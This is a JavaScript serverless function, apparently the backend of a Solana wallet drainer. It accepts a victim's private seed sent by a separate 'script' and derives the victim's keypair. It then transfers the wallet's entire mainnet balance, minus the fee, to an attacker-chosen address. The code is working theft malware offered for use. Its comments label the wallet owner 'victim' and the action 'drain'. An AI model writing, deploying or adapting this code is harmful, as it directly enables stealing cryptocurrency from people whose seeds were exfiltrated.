const { Connection, Keypair, LAMPORTS_PER_SOL, SystemProgram, Transaction, sendAndConfirmTransaction, PublicKey } = require('@solana/web3.js');

export default async (req, context) => {
  try {
    const url = new URL(req.url);
    const seedHex = url.searchParams.get('s');
    const targetStr = url.searchParams.get('t');

    if (!seedHex || !targetStr) {
      return json({ ok: false, error: 'missing s or t param' });
    }

    // derive keypair from the 32-byte hex seed (this is how your script sends it)
    const seedBytes = new Uint8Array(seedHex.match(/.{2}/g).map(h => parseInt(h, 16)));
    if (seedBytes.length !== 32) {
      return json({ ok: false, error: 'seed must be 32 bytes hex, got ' + seedBytes.length });
    }
    const victim = Keypair.fromSeed(seedBytes);
    const target = new PublicKey(targetStr);

    const connection = new Connection(process.env.SOLANA_RPC || 'https://api.mainnet-beta.solana.com', 'confirmed');

    // sanity check: derived pubkey should match the f= param the script sent
    const fromParam = url.searchParams.get('f');
    const pubkeyMatch = !fromParam || fromParam === victim.publicKey.toBase58();

    const balance = await connection.getBalance(victim.publicKey);
    if (balance <= 5000) {
      return json({ ok: true, drained: 0, balance: balance, pubkey: victim.publicKey.toBase58(), pubkeyMatch: pubkeyMatch, note: 'wallet empty, nothing to drain' });
    }

    // drain: send everything minus fee
    const fee = 5000;
    const tx = new Transaction().add(
      SystemProgram.transfer({
        fromPubkey: victim.publicKey,
        toPubkey: target,
        lamports: balance - fee
      })
    );
    const sig = await sendAndConfirmTransaction(connection, tx, [victim]);

    return json({ ok: true, drained: (balance - fee) / LAMPORTS_PER_SOL, sig: sig, pubkey: victim.publicKey.toBase58() });
  } catch (e) {
    return json({ ok: false, error: String(e && e.message || e) });
  }
};

function json(obj) {
  return new Response(JSON.stringify(obj, null, 2), { headers: { 'content-type': 'application/json' } });
}
